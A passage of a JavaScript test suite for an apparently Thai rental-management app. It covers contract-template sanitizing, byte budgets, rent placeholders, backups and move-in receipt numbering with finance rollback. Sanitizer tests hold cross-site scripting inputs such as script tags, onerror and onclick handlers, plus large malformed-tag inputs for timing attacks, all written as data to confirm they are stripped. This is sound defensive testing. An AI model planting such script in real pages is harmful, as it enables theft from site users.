  check('ไม่มีแม่แบบที่ใช้ได้เหลือ: พิมพ์สัญญาได้ด้วยแม่แบบเริ่มต้น', (() => { const r = as('contract.render', { tenancyId: tid1 }); return [r.ok, r.data.templateName, r.data.html.indexOf('สัญญาเช่าห้องพัก') >= 0]; })(), [true, 'Template ที่ 1', true]);
  const hardDel = readRows_(SHEETS.CONTRACT_TEMPLATES); hardDel.forEach(x => deleteRow_(SHEETS.CONTRACT_TEMPLATES, x._row, x));

// ---- รอบแก้ผลตรวจความปลอดภัย: ตัวกรองเวลาเชิงเส้น · กรองตอนอ่าน · งบขนาดแถวเป็นไบต์ ----
  { const N = 200 * 1024;
    const shapes = { 'แท็กเปิดไม่ปิด': '<p ', 'แอตทริบิวต์ไม่มีค่า': '<p a=', 'เครื่องหมายคำพูดไม่ปิด': '<p a="', 'อัญประกาศเดี่ยวไม่ปิด': "<p a='", 'แท็กปิดค้าง': '</p ', 'ความเห็นไม่ปิด': '<!--', 'a ค้าง': '<a ', 'script ค้าง': '<script ', 'ตัวเปิดล้วน': '<', 'ทับเอียงค้าง': '<p/', 'ซ้อนแท็กปล่อยเปิด': '<div><p a="x" ', 'ชื่อแท็กยาว': '<pppppppppp', 'ล้อมคำพูดสลับ': '<p a=\'"' };
    const slow = []; const unsafe = [];
    Object.keys(shapes).forEach(k => {
      const input = shapes[k].repeat(Math.ceil(N / shapes[k].length)).slice(0, N);
      [input, input + '>', '>' + input, input + 'a="x>', input.slice(0, 50000), input.slice(0, 50000) + '>'].forEach((inp, j) => {
        const t0 = Date.now(); let o; try { o = S(inp); } catch (e) { o = /ยาวเกินไป/.test(e.message) ? '' : null; }   // เกินขนาดหลัง escape = ปฏิเสธ (ถือว่าปลอดภัย)
        const ms = Date.now() - t0;
        if (ms > 1000) slow.push(k + '#' + j + ':' + ms + 'ms');
        if (o === null || !(wellFormed(o) && noExec(o) && balanced(o))) unsafe.push(k + '#' + j);
      });
    });
    check('ตัวกรอง: ข้อความโจมตีเวลา (แท็ก/คำพูด/ความเห็นไม่ปิด 200 KB ' + Object.keys(shapes).length * 6 + ' แบบ) กรองเสร็จภายใน 1 วินาทีต่อแบบ', slow, []);
    check('ตัวกรอง: ผลลัพธ์ของข้อความ 200 KB เหล่านั้นยังปลอดภัยและแท็กปิดครบ', unsafe, []);
    const small = '<p a="x>hello <b>ok</b>'; check('ตัวกรอง: แท็กที่ค้างจนท้ายข้อความ = ที่เหลือเป็นข้อความทั้งหมด (escape) · แท็กก่อนหน้ายังอยู่', [S('<b>ก</b>' + small), S(S('<b>ก</b>' + small)) === S('<b>ก</b>' + small)], ['<b>ก</b>&lt;p a="x&gt;hello &lt;b&gt;ok&lt;/b&gt;', true]);
  }
  { const rowRaw = insertRow_(SHEETS.CONTRACT_TEMPLATES, { id: 'CT-RAW1', name: 'ดิบ', html: '<p onclick="x()">{ชื่อผู้เช่า}</p><script>alert(1)</script><img src=x onerror=alert(2)>', isDefault: false, archived: false, createdAt: '', createdBy: '', updatedAt: '', updatedBy: '', history: JSON.stringify([{ at: 'x', by: 'y', html: '<script>1</script><p>เก่า</p>' }]) });
    const g = as('contractTpl.get', { id: 'CT-RAW1' }), g2 = as('contractTpl.get', { id: 'CT-RAW1', historyIndex: 0 }), l = as('contractTpl.preview', { id: 'CT-RAW1' });
    check('อ่านแม่แบบที่ถูกเขียนตรง (ข้ามตัวกรอง): get/ประวัติ/ตัวอย่าง คืนข้อความที่กรองแล้วเท่านั้น', [g.data.template.html, g2.data.historyHtml, /<script|onclick|<img/.test(l.data.html)], ['<p>{ชื่อผู้เช่า}</p>', '<p>เก่า</p>', false]);
    const sv = as('contractTpl.save', { id: 'CT-RAW1', name: 'ดิบ', html: '<p onclick="x()">ใหม่<script>1</script></p>' });
    check('บันทึกทับ: ข้อความที่ส่งกลับกรองแล้ว · ประวัติที่ถูกเขียนตรงยังอ่านผ่านตัวกรอง', [sv.data.template.html, sv.data.template.history.length], ['<p>ใหม่</p>', 2]);
    deleteRow_(SHEETS.CONTRACT_TEMPLATES, findRow_(SHEETS.CONTRACT_TEMPLATES, 'CT-RAW1')._row, findRow_(SHEETS.CONTRACT_TEMPLATES, 'CT-RAW1')); }
  { const th = 'ก'.repeat(190000), h1 = (n) => ({ at: 'x', by: 'y', html: 'ก'.repeat(n) });
    check('งบขนาดแถวนับเป็นไบต์ UTF-8: ไทย 3 ไบต์/ตัว · อีโมจิ 4 · ASCII 1', [contractBytes_('ก'), contractBytes_('a'), contractBytes_('\uD83D\uDE00'), contractBytes_('é'), contractBytes_('')], [3, 1, 4, 2, 0]);
    const kept = contractHistoryTrim_([h1(300000), h1(300000), h1(300000), h1(300000)], 'x'.repeat(100));
    check('ตัดประวัติตามไบต์ของ JSON ที่เก็บจริง: เก่าสุดออกก่อน ที่เหลือรวมไม่เกิน 1.5 MB', [kept.length, contractBytes_('x'.repeat(100)) + contractBytes_(JSON.stringify(kept)) <= 1500000], [1, true]);
    check('ข้อความปัจจุบันอย่างเดียวเกินงบ: ปฏิเสธชัดเจน (ไม่ตัดข้อความ)', (() => { try { contractHistoryTrim_([], 'ก'.repeat(500001)); return 'ผ่าน'; } catch (e) { return /ใหญ่เกินไป/.test(e.message); } })(), true);
    const idt = as('contractTpl.save', { name: 'งบไบต์', html: '<p>' + th + '</p>' }).data.template.id;
    for (let i = 0; i < 6; i++) as('contractTpl.save', { id: idt, name: 'งบไบต์', html: '<p>' + i + th + '</p>' });
    const rb = findRow_(SHEETS.CONTRACT_TEMPLATES, idt), bytes = contractBytes_(rb.html) + contractBytes_(rb.history);
    check('บันทึกไทยยาวหลายรอบ: ไบต์จริงของแถว (ข้อความ + ประวัติ) ไม่เกิน 1.5 MB · ยังเก็บประวัติรุ่นล่าสุดไว้', [bytes <= 1500000, JSON.parse(rb.history).length >= 1, JSON.parse(rb.history).length < 6, JSON.parse(rb.history).pop().html.indexOf('4') >= 0], [true, true, true, true]);
    deleteRow_(SHEETS.CONTRACT_TEMPLATES, rb._row, rb); }


  // ---- รอบแก้ผลตรวจภาพรวม: ค่าเช่าว่าง/ไม่มีแถวตั้งค่าบิล · ชื่อช่องที่ถูกแท็กคั่น ----
  { const MT = '<p>{ค่าเช่าห้อง}|{ค่าเช่าเฟอร์นิเจอร์}|{ค่าเช่าห้องไม่รวมค่าเฟอร์นิเจอร์}|{ค่าเช่าห้องภาษาไทย}</p>';
    const tpl = as('contractTpl.save', { name: 'ค่าเช่า', html: MT }).data.template.id;
    const brRow = findRow_(SHEETS.BILL_ROOMS, '112', 'room');
    updateRow_(SHEETS.BILL_ROOMS, brRow._row, Object.assign({}, brRow, { rentRoom: '', rentFurniture: '' }));
    const m1 = as('contract.render', { tenancyId: tid2 }).data;
    check('ค่าเช่าในตั้งค่าบิลว่าง: ไม่พิมพ์ 0/ศูนย์บาท · ขึ้นเป็นช่องขาด', [m1.html.indexOf('0|') < 0, m1.html.indexOf('ศูนย์') < 0, m1.missing.indexOf('ค่าเช่าห้อง') >= 0, m1.missing.indexOf('ค่าเช่าเฟอร์นิเจอร์') >= 0, m1.missing.indexOf('ค่าเช่าห้องภาษาไทย') >= 0], [true, true, true, true, true]);
    updateRow_(SHEETS.BILL_ROOMS, brRow._row, Object.assign({}, brRow, { rentRoom: 3000, rentFurniture: '' }));
    const m2 = as('contract.render', { tenancyId: tid2 }).data;
    check('ค่าห้องมีแต่ค่าเฟอร์นิเจอร์ว่าง: ค่าเช่ารวม = ค่าห้อง · เฟอร์นิเจอร์ขึ้นเป็นช่องขาด', [m2.html.indexOf('3,000|' + CONTRACT_BLANK + '|3,000|') >= 0, m2.missing], [true, ['ค่าเช่าเฟอร์นิเจอร์']]);
    deleteRow_(SHEETS.BILL_ROOMS, brRow._row, findRow_(SHEETS.BILL_ROOMS, '112', 'room'));
    const rm = findRow_(SHEETS.ROOMS, '112', 'room'); updateRow_(SHEETS.ROOMS, rm._row, Object.assign({}, rm, { rent: 2700 }));
    const m3 = as('contract.render', { tenancyId: tid2 }).data;
    check('ไม่มีแถวตั้งค่าบิล: ใช้ค่าเช่าในทะเบียนห้อง (เหมือนหน้าตั้งค่า) · เฟอร์นิเจอร์ 0', m3.html.replace(/<[^>]*>/g, '').split('|').slice(0, 3), ['2,700', '0', '2,700']);
    updateRow_(SHEETS.ROOMS, rm._row, Object.assign({}, findRow_(SHEETS.ROOMS, '112', 'room'), { rent: '' }));
    const m4 = as('contract.render', { tenancyId: tid2 }).data;
    check('ไม่มีแถวตั้งค่าบิลและไม่มีค่าเช่าในทะเบียน: ขึ้นเป็นช่องขาด ไม่ใช่ 0', [m4.missing.indexOf('ค่าเช่าห้อง') >= 0, m4.html.indexOf('ศูนย์') < 0], [true, true]);
    as('billRoom.save', { rooms: ['112'], patch: { rentRoom: 3000, rentFurniture: 0, elecMethod: '', waterMethod: '' } });
    deleteRow_(SHEETS.CONTRACT_TEMPLATES, findRow_(SHEETS.CONTRACT_TEMPLATES, tpl)._row, findRow_(SHEETS.CONTRACT_TEMPLATES, tpl)); }
  check('ชื่อช่องที่ถูกแท็กตกแต่งคั่น {ชื่อ<b>ผู้เช่า</b>} → รวมเป็น {ชื่อผู้เช่า} (กรองซ้ำได้ผลเดิม)', [S('<p>{ชื่อ<b>ผู้เช่า</b>}</p>'), S(S('<p>{ชื่อ<b>ผู้เช่า</b>}</p>')), S('<p>{ชื่อ<span style="font-weight:bold;">ผู้</span>เช่า}</p>'), S('{ห้อง<br>พัก}')], ['<p>{ชื่อผู้เช่า}</p>', '<p>{ชื่อผู้เช่า}</p>', '<p>{ชื่อผู้เช่า}</p>', '{ห้องพัก}']);
  check('ปีกกาที่แท็กไม่ครบคู่ในตัวเอง ไม่แตะ (ไม่ทำโครงสร้างเสีย) · ยาวเกิน 60 ตัวไม่แตะ', [S('<b>{ชื่อ</b>ผู้เช่า}'), S('{<b>' + 'ก'.repeat(70) + '</b>}')], ['<b>{ชื่อ</b>ผู้เช่า}', '{<b>' + 'ก'.repeat(70) + '</b>}']);
  check('ช่องที่ถูกแท็กคั่น: เติมค่าได้ตอนพิมพ์ (บันทึกผ่านตัวกรองแล้ว)', (() => { const id = as('contractTpl.save', { name: 'แท็กคั่น', html: '<p>{หมายเลข<b>ห้อง</b>พัก}</p>' }).data.template; const h = findRow_(SHEETS.CONTRACT_TEMPLATES, id.id).html; deleteRow_(SHEETS.CONTRACT_TEMPLATES, findRow_(SHEETS.CONTRACT_TEMPLATES, id.id)._row, findRow_(SHEETS.CONTRACT_TEMPLATES, id.id)); return [h, contractUnknownWarn_(h)]; })(), ['<p>{หมายเลขห้องพัก}</p>', []]);

  // ---- ผู้แก้ไขถูกจดไว้ (เรียกตรงด้วยชื่อผู้ใช้) ----
  { const a = contractTplSave_({ name: 'ทดสอบผู้แก้', html: '<p>1</p>' }, ROLE.ADMIN, 'tester'); const b = contractTplSave_({ id: a.template.id, name: 'ทดสอบผู้แก้', html: '<p>2</p>' }, ROLE.ADMIN, 'tester2');
    const c = contractSaveRoomText_({ tenancyId: tid1, html: '<p>ก</p>' }, ROLE.ADMIN, 'tester3');
    check('จดชื่อผู้แก้: แม่แบบ (สร้าง/แก้/ประวัติ) · ข้อความเฉพาะห้อง', [findRow_(SHEETS.CONTRACT_TEMPLATES, a.template.id).createdBy, b.template.updatedBy, b.template.history.length, contractTplHistory_(findRow_(SHEETS.CONTRACT_TEMPLATES, a.template.id))[0].by, findRow_(SHEETS.TENANCIES, tid1).contractHtmlBy, c.tenancy.hasRoomText], ['tester', 'tester2', 1, 'tester2', 'tester3', true]);
    deleteRow_(SHEETS.CONTRACT_TEMPLATES, findRow_(SHEETS.CONTRACT_TEMPLATES, a.template.id)._row, findRow_(SHEETS.CONTRACT_TEMPLATES, a.template.id)); as('contract.resetRoomText', { tenancyId: tid1 }); }

  // ---- ไฟล์สำรอง ----
  as('contractTpl.save', { name: 'แม่แบบสำรอง', html: '<h2>สัญญา</h2><p>{ชื่อผู้เช่า}</p>' });
  as('contract.saveRoomText', { tenancyId: tid1, html: '<p>เฉพาะห้อง 111</p>' });
  const dump = billBackupDump_();
  check('ไฟล์สำรอง: มีแม่แบบ (พร้อมประวัติ) และข้อความเฉพาะห้อง · ไม่มีข้อมูลส่วนบุคคลของผู้เช่าติดไป', [dump.sheets.ContractTemplates.length, dump.sheets.ContractTemplates[0].name, 'history' in dump.sheets.ContractTemplates[0], dump.sheets.Tenancies.filter(x => x.id === tid1)[0].contractHtml, JSON.stringify(dump).indexOf(ID) < 0, JSON.stringify(dump).indexOf(PH) < 0, dump.counts.ContractTemplates], [1, 'แม่แบบสำรอง', true, '<p>เฉพาะห้อง 111</p>', true, true, 1]);
  [SHEETS.CONTRACT_TEMPLATES, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
}
onCloudflare_ = _cfHost;


console.log('\n── 2c-1. ใบเสร็จแรกเข้า RI/RD: เลขเอกสารทั่วไป · ตาราง MoveInReceipts · ร่าง/ยืนยัน/ยกเลิก ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.HORGA_RECEIPTS].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  const props = PropertiesService.getScriptProperties();
  ['RI', 'RD', 'RC'].forEach(pf => ['202503', '202504', '202506', '202507'].forEach(m => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
  ['bill_rc_horga_last', 'bill_ri_horga_last', 'bill_rd_horga_last'].forEach(k => setSetting_(k, ''));
  horgaSeqReset_();

  // ---- ตาราง/สิทธิ์/เส้นทาง ----
  check('MoveInReceipts อยู่ใน BILL_SHEETS · ไม่ซิงก์ · มีช่องครบตามสเปก', [BILL_SHEETS.indexOf('MoveInReceipts') >= 0, syncable_('MoveInReceipts'),
    ['id', 'kind', 'status', 'docNo', 'tenancyId', 'room', 'payer', 'payDate', 'lines', 'amountSatang', 'forMonth', 'channel', 'accountId', 'slips', 'financeId', 'replacesDocNo', 'note', 'confirmedBy', 'confirmedAt', 'cancelledBy', 'cancelledAt', 'cancelReason', 'history', 'updatedAt'].every(k => SCHEMA.MoveInReceipts.some(c => c.key === k))],
    [true, false, true]);
  const acts = ['movein.draft.save', 'movein.confirm', 'movein.cancel', 'movein.list'];
  check('คำสั่ง movein มีครบทุกเส้นทาง · ยืนยัน/ยกเลิก = ADMIN_ONLY · ร่าง/รายการไม่ใช่ · เขียน = WRITE+MUTATING', [acts.filter(a => typeof API_ROUTES[a] !== 'function').length,
    acts.map(a => ADMIN_ONLY_ACTIONS.test(a)), acts.map(a => WRITE_ACTIONS.test(a) && MUTATING_ACTIONS.test(a))],
    [0, [false, true, true, false], [true, true, true, false]]);
  check('ใช้ไม่ได้นอก Cloudflare', (() => { onCloudflare_ = _cfHost; const r = [as('movein.list').ok, as('movein.draft.save', { record: {} }).ok]; onCloudflare_ = () => true; return r; })(), [false, false]);

  // ---- ค่าตั้งเลขล่าสุดจาก Horga ----
  const sv = (k, v) => as('billBuilding.save', { values: { [k]: v } }).ok;
  check('ค่าตั้ง bill_ri/rd_horga_last: รูปแบบผิดถูกปฏิเสธ · ว่างรับได้', [sv('bill_ri_horga_last', 'RC202504000007'), sv('bill_ri_horga_last', 'RI20250400007'), sv('bill_rd_horga_last', 'RD202513000001'), sv('bill_rd_horga_last', 'RI202504000001'),
    sv('bill_ri_horga_last', 'RI202504000007'), sv('bill_rd_horga_last', 'RD202504000003'), sv('bill_ri_horga_last', ''), sv('bill_rd_horga_last', '')], [false, false, false, false, true, true, true, true]);

  // ---- ตัวช่วยสร้างการเข้าพัก ----
  const mkTen = (room, name, moveIn) => as('tenancy.save', { record: { room: room, tenant: { name: name, phone: '08' + room + '00000' }, moveInDate: moveIn || '2025-03-01', contractStart: moveIn || '2025-03-01', contractMonths: 12 } }).data.tenancy.id;
  const T = {}; ['111', '112', '113', '114', '115', '116', '117', '118'].forEach(r => { T[r] = mkTen(r, 'ผู้เช่าทดสอบ ' + r); });
  const L = (satang, label, key) => ({ key: key || 'other', label: label || 'ค่าเช่า', satang: satang });
  const draft = (tid, kind, lines, extra) => as('movein.draft.save', { record: Object.assign({ tenancyId: tid, kind: kind, lines: lines }, extra || {}) });
  const rows = () => readRows_(SHEETS.MOVEIN_RECEIPTS);
  const fresh = id => { const r = findRow_(SHEETS.MOVEIN_RECEIPTS, id); return r ? r.updatedAt : undefined; };
  const conf = (id, extra) => as('movein.confirm', Object.assign({ id: id, payDate: '2025-03-10', channel: 'เงินสด', expectUpdatedAt: fresh(id) }, extra || {}));

  // ---- ร่าง ----
  const d1 = draft(T['111'], 'RI', [L(350000, 'ค่าเช่าเดือนแรก', 'rent'), L(50000, 'ค่าส่วนกลาง', 'svc:1')]);
  check('สร้างร่าง RI: รอชำระ · ไม่มีเลข · ยอด = ผลรวมสตางค์ · forMonth = เดือนเข้าพัก · ชื่อผู้จ่ายมาจากผู้เช่า', [d1.ok, d1.data.receipt.status, d1.data.receipt.docNo, d1.data.receipt.amountSatang, d1.data.receipt.forMonth, d1.data.receipt.payer, d1.data.receipt.room, d1.data.receipt.lines.length],
    [true, 'รอชำระ', '', 400000, '2025-03', 'ผู้เช่าทดสอบ 111', '111', 2]);
  const d1id = d1.data.receipt.id;
  check('ร่างยังไม่ออกเลข/ยังไม่ขยับ high-water', [billDocNextNo_('RI', '2025-03'), props.getProperty('BILL_RI_HW_202503')], ['RI202503000001', null]);
  check('ซ้ำ: การเข้าพักเดียวกันมี RI ที่ไม่ยกเลิกอยู่แล้ว → ปฏิเสธ · RD ได้แยกต่างหาก', [draft(T['111'], 'RI', [L(100)]).ok, draft(T['111'], 'RD', [L(350000, 'เงินประกัน', 'deposit')]).ok], [false, true]);
  const d1b = as('movein.draft.save', { record: { id: d1id, lines: [L(360000, 'ค่าเช่าเดือนแรก', 'rent')], note: 'แก้ยอด' }, expectUpdatedAt: d1.data.receipt.updatedAt });
  check('แก้ร่างได้ (ยอด/หมายเหตุ/ประวัติ) · รหัสเดิม', [d1b.ok, d1b.data.receipt.id, d1b.data.receipt.amountSatang, d1b.data.receipt.note, d1b.data.receipt.history.length], [true, d1id, 360000, 'แก้ยอด', 2]);
  check('แก้ร่างด้วย updatedAt เก่า (มีคนแก้ไปแล้ว) → ปฏิเสธ · ตารางไม่เปลี่ยน', [(r => [r.ok, /ถูกแก้ไขไปแล้ว/.test(r.error || '')])(as('movein.draft.save', { record: { id: d1id, lines: [L(1)] }, expectUpdatedAt: '1999-01-01T00:00:00.000Z' })), findRow_(SHEETS.MOVEIN_RECEIPTS, d1id).amountSatang], [[false, true], 360000]);
  const noExp = as('movein.draft.save', { record: { id: d1id, lines: [L(1)] } }), noExpC = as('movein.confirm', { id: d1id, payDate: '2025-03-10', channel: 'เงินสด' });
  check('ต้องส่ง expectUpdatedAt: แก้ร่างที่มีอยู่/ยืนยัน ไม่ส่ง → ปฏิเสธ · ตารางไม่เปลี่ยน · สร้างร่างใหม่ไม่ต้องส่ง', [noExp.ok, /expectUpdatedAt/.test(noExp.error || ''), noExpC.ok, /expectUpdatedAt/.test(noExpC.error || ''), as('movein.confirm', { id: d1id, payDate: '2025-03-10', channel: 'เงินสด', expectUpdatedAt: '' }).ok, findRow_(SHEETS.MOVEIN_RECEIPTS, d1id).status, findRow_(SHEETS.MOVEIN_RECEIPTS, d1id).amountSatang], [false, true, false, true, false, 'รอชำระ', 360000]);
  const bad = (lines, tid, kind) => as('movein.draft.save', { record: { tenancyId: tid || T['112'], kind: kind || 'RI', lines: lines } });
  check('ตรวจบรรทัด: ว่าง · เศษสตางค์ · 0 · ข้อความ · ผลรวมติดลบ · ไม่มีชื่อ · เกิน 30 บรรทัด · ไม่พบการเข้าพัก · ชนิดผิด',
    [bad([]).ok, bad([L(10.5)]).ok, bad([L(0)]).ok, bad([L('abc')]).ok, bad([L(100), L(-200, 'หัก')]).ok, bad([{ satang: 100 }]).ok, bad(Array.from({ length: 31 }, () => L(1))).ok, bad([L(1)], 'TC-none').ok, bad([L(1)], T['112'], 'RC').ok],
    [false, false, false, false, false, false, false, false, false]);
  check('จำนวนสตางค์เข้มงวด: เลขเต็ม/สตริงเลขเต็มผ่าน · 1e3, 0x10, อาเรย์, วัตถุ, boolean, ว่าง, ช่องว่างกลาง, ทศนิยม, +5 → ปฏิเสธ', [['100', ' -100 ', 100, -7].map(v => moveInCleanSatang_(v, 'x')), ['1e3', '0x10', [5], { a: 1 }, true, '', '1 0', '1.5', '--5', '+5', 1e3 + 0.5, NaN].map(v => { try { moveInCleanSatang_(v, 'x'); return true; } catch (e) { return false; } })], [[100, -100, 100, -7], Array(12).fill(false)]);
  check('บรรทัดติดลบได้เมื่อผลรวม ≥ 0 (หักค่าจอง) · ยอดรวมเป็น 0 ได้ที่ร่าง RD', [(r => [r.ok, r.ok && r.data.receipt.amountSatang])(draft(T['112'], 'RD', [L(300000, 'เงินประกัน', 'deposit'), L(-300000, 'หักค่าจองห้องพัก', 'other')])), rows().length], [[true, 0], 3]);
  check('ไม่มีวันที่เข้าพัก → ร่าง RI ไม่ได้', (() => { const t = findRow_(SHEETS.TENANCIES, T['113']); updateRow_(SHEETS.TENANCIES, t._row, Object.assign({}, t, { moveInDate: '' })); const r = draft(T['113'], 'RI', [L(1000)]); updateRow_(SHEETS.TENANCIES, findRow_(SHEETS.TENANCIES, T['113'])._row, Object.assign({}, findRow_(SHEETS.TENANCIES, T['113']), { moveInDate: '2025-03-01' })); return [r.ok, /วันที่เข้าพัก/.test(r.error || '')]; })(), [false, true]);

  // ---- สิทธิ์ ----
  const e1 = ed('movein.draft.save', { record: { tenancyId: T['113'], kind: 'RI', lines: [L(500000, 'ค่าเช่า', 'rent')] } });
  check('ผู้แก้ไข: สร้าง/แก้ร่างได้ · ยืนยัน/ยกเลิกไม่ได้ · ผู้ดูอย่างเดียวสร้างไม่ได้', [e1.ok, ed('movein.confirm', { id: e1.data.receipt.id, payDate: '2025-03-10', channel: 'เงินสด' }).ok, ed('movein.cancel', { id: e1.data.receipt.id, reason: 'ทดสอบสิทธิ์' }).ok, vw('movein.draft.save', { record: { tenancyId: T['114'], kind: 'RI', lines: [L(1)] } }).ok, findRow_(SHEETS.MOVEIN_RECEIPTS, e1.data.receipt.id).status],
    [true, false, false, false, 'รอชำระ']);
  const vl = vw('movein.list', { tenancyId: T['113'] });
  check('ผู้ดูอย่างเดียว: อ่านรายการได้ แต่ชื่อผู้จ่าย/หมายเหตุ/สลิปถูกซ่อน', [vl.ok, vl.data.receipts.length, vl.data.receipts[0].payer, vl.data.receipts[0].amountSatang, vl.data.receipts[0].slips], [true, 1, '', 500000, []]);

  // ---- ยืนยัน: เลขเอกสาร ----
  const rcBefore = billRcNextNo_('2025-03');
  const bc1 = conf(d1id, { channel: 'หุ้น' }), bc2 = conf(d1id, { payDate: '2999-01-01' }), bc3 = conf(d1id, { channel: 'โอน' });
  check('ยืนยันไม่สำเร็จ (ช่องทางผิด/วันอนาคต/โอนไม่มีบัญชี): ไม่ออกเลข · ไม่ขยับ high-water · ร่างยังแก้ได้', [bc1.ok, bc2.ok, bc3.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, d1id).status, findRow_(SHEETS.MOVEIN_RECEIPTS, d1id).docNo, props.getProperty('BILL_RI_HW_202503')], [false, false, false, 'รอชำระ', '', null]);
  const c1 = conf(d1id);
  check('ยืนยัน RI: เลข RI + 202503 + 000001 · ออกแล้ว · high-water ขยับหลังเขียนแถว · ยอดคงเดิม', [c1.ok, c1.data.receipt.docNo, c1.data.receipt.status, c1.data.receipt.amountSatang, c1.data.receipt.confirmedBy, props.getProperty('BILL_RI_HW_202503')], [true, 'RI202503000001', 'ออกแล้ว', 360000, '', '1']);
  const rd1 = rows().filter(r => r.kind === 'RD' && String(r.tenancyId) === T['111'])[0];
  const c2 = conf(rd1.id);
  check('ยืนยัน RD: เลขแยกชุดของตัวเอง เริ่ม 000001 ไม่ชนกับ RI · RC ถัดไปไม่เปลี่ยน', [c2.data.receipt.docNo, props.getProperty('BILL_RD_HW_202503'), billRcNextNo_('2025-03'), rcBefore], ['RD202503000001', '1', rcBefore, 'RC202503000001']);
  const e2 = ed('movein.draft.save', { record: { id: e1.data.receipt.id, lines: [L(500000, 'ค่าเช่า', 'rent')] }, expectUpdatedAt: fresh(e1.data.receipt.id) });
  const c3 = conf(e1.data.receipt.id);
  check('RI ใบที่สองของเดือนเดียวกัน = 000002 (ต่อจากใบแรก)', [e2.ok, c3.data.receipt.docNo], [true, 'RI202503000002']);
  // ---- Finance (2c ขั้น 2) ----
  const f1 = findRow_(SHEETS.FINANCE, c1.data.receipt.financeId);
  check('ยืนยัน RI: ลงรายรับค่าเช่าในชีต Finance (บาท = สตางค์/100) · หมายเหตุขึ้นต้นเลข RI + ห้อง · เก็บ financeId · ช่องทางเงินสด', [!!f1, f1 && f1.kind, f1 && f1.flow, f1 && Number(f1.amount), f1 && f1.note, f1 && f1.channel, c1.data.receipt.financeId === f1.id], [true, 'รายรับค่าเช่า', 'รายรับ', 3600, 'RI202503000001 ห้อง 111', 'เงินสด', true]);
  check('ยืนยัน RD: ไม่ลง Finance เด็ดขาด (financeId ว่าง · ไม่มีแถวที่หมายเหตุขึ้นต้น RD)', [c2.data.receipt.financeId, readRows_(SHEETS.FINANCE).filter(f => /^RD\d{12}/.test(String(f.note || ''))).length], ['', 0]);
  check('แถวรายรับของ RI ที่ออกแล้ว แก้/ลบจากหน้ารายรับ-รายจ่ายไม่ได้ (ผูกกับใบ)', [as('finance.delete', { id: f1.id }).ok, /ผูกกับใบเสร็จ RI202503000001/.test(as('finance.delete', { id: f1.id }).error || ''), !!findRow_(SHEETS.FINANCE, f1.id)], [false, true, true]);
  check('ยืนยัน RI ไม่สำเร็จ (ตารางใบเขียนไม่ได้) → ลบรายรับที่เพิ่งลงคืน · ใบยังรอชำระ ไม่มีเลข', (() => {
    const dd0 = draft(T['118'], 'RI', [L(123400, 'ค่าเช่า', 'rent')]), id0 = dd0.data.receipt.id, nFin = readRows_(SHEETS.FINANCE).length, orig = updateRow_;
    updateRow_ = function (sh, row, obj) { if (sh === SHEETS.MOVEIN_RECEIPTS) throw new Error('boom'); return orig.apply(this, arguments); };
    let r; try { r = conf(id0); } finally { updateRow_ = orig; }
    const after = findRow_(SHEETS.MOVEIN_RECEIPTS, id0);
    as('movein.cancel', { id: id0, reason: 'ล้างหลังทดสอบ' });
    return [r.ok, readRows_(SHEETS.FINANCE).length === nFin, after.status, after.docNo, after.financeId];
  })(), [false, true, 'รอชำระ', '', '']);
  check('ยกเลิก RI ไม่สำเร็จ (ตารางใบเขียนไม่ได้) → รายรับที่ลบไปถูกคืน (รหัส/ยอดเดิม) · ใบยังออกแล้ว', (() => {
    const orig = updateRow_;
    updateRow_ = function (sh, row, obj) { if (sh === SHEETS.MOVEIN_RECEIPTS) throw new Error('boom'); return orig.apply(this, arguments); };
    let r; try { r = as('movein.cancel', { id: c3.data.receipt.id, reason: 'ทดสอบคืนรายรับ' }); } finally { updateRow_ = orig; }
    const fr = findRow_(SHEETS.FINANCE, c3.data.receipt.financeId);
    return [r.ok, !!fr, fr && Number(fr.amount), findRow_(SHEETS.MOVEIN_RECEIPTS, c3.data.receipt.id).status];
  })(), [false, true, 5000, 'ออกแล้ว']);
  check('ใบที่ออกแล้วแก้/ยืนยันซ้ำไม่ได้', [as('movein.draft.save', { record: { id: d1id, lines: [L(1)] } }).ok, conf(d1id).ok, findRow_(SHEETS.MOVEIN_RECEIPTS, d1id).amountSatang], [false, false, 360000]);
  check('RD ยอดรวม 0 (หักค่าจองเต็ม) ยืนยันได้ · RI ยอด 0 ยืนยันไม่ได้', (() => {
    const z = rows().filter(r => r.kind === 'RD' && String(r.tenancyId) === T['112'])[0];
    const ok = conf(z.id);
    const zi = draft(T['112'], 'RI', [L(100), L(-100, 'หัก')]);
    const bad2 = conf(zi.data.receipt.id);
    as('movein.cancel', { id: zi.data.receipt.id, reason: 'ทดสอบยอดศูนย์' });
    return [ok.ok, ok.ok && ok.data.receipt.amountSatang, bad2.ok, /มากกว่า 0/.test(bad2.error || '')];
  })(), [true, 0, false, true]);

  // ---- ยกเลิก ----
  const cx = as('movein.cancel', { id: d1id, reason: 'กรอกยอดผิด' });
  check('ยกเลิกใบที่ออกแล้ว: เลขคงอยู่ · แถวไม่หาย · เหตุผลถูกบันทึก · ยกเลิกซ้ำไม่ได้', [cx.ok, cx.data.receipt.status, cx.data.receipt.docNo, cx.data.receipt.cancelReason, as('movein.cancel', { id: d1id, reason: 'อีกครั้ง' }).ok], [true, 'ยกเลิก', 'RI202503000001', 'กรอกยอดผิด', false]);
  check('ยกเลิก RI ที่ออกแล้ว: แถวรายรับของใบนั้นถูกลบ · แถวรายรับของใบอื่นยังอยู่', [!!findRow_(SHEETS.FINANCE, c1.data.receipt.financeId), !!findRow_(SHEETS.FINANCE, c3.data.receipt.financeId)], [false, true]);
  check('ยกเลิก: เหตุผลสั้นไป/ไม่ใส่ → ปฏิเสธ', [as('movein.cancel', { id: c3.data.receipt.id, reason: 'ก' }).ok, as('movein.cancel', { id: c3.data.receipt.id }).ok], [false, false]);
